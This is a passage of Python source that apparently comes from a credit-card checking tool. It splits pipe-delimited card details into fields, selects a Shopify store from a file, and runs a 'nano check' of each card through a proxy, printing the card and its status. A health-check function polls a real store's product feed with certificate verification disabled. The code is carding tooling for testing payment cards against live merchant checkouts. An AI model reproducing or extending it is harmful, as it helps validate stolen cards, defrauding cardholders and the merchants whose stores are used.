    parts = test_card.split("|")

    shopify_site = shopify_check_from_file()
    print(f"Using Shopify site: {shopify_site}")

    status, proxy = shopify_nano_check(parts[0], parts[1], parts[2], parts[3], shopify_site)

    print(f"Card: {parts[0]}")
    print(f"Status: {status}")
    print(f"Proxy: {proxy}")


def health_check() -> bool:
    """Quick health check for Shopify API connectivity"""
    try:
        # Check known working Shopify store
        test_url = "https://shopzone.nz/products.json?limit=1"
        response = requests.get(test_url, timeout=5, verify=False)
        return response.status_code == 200
    except Exception:
        return False

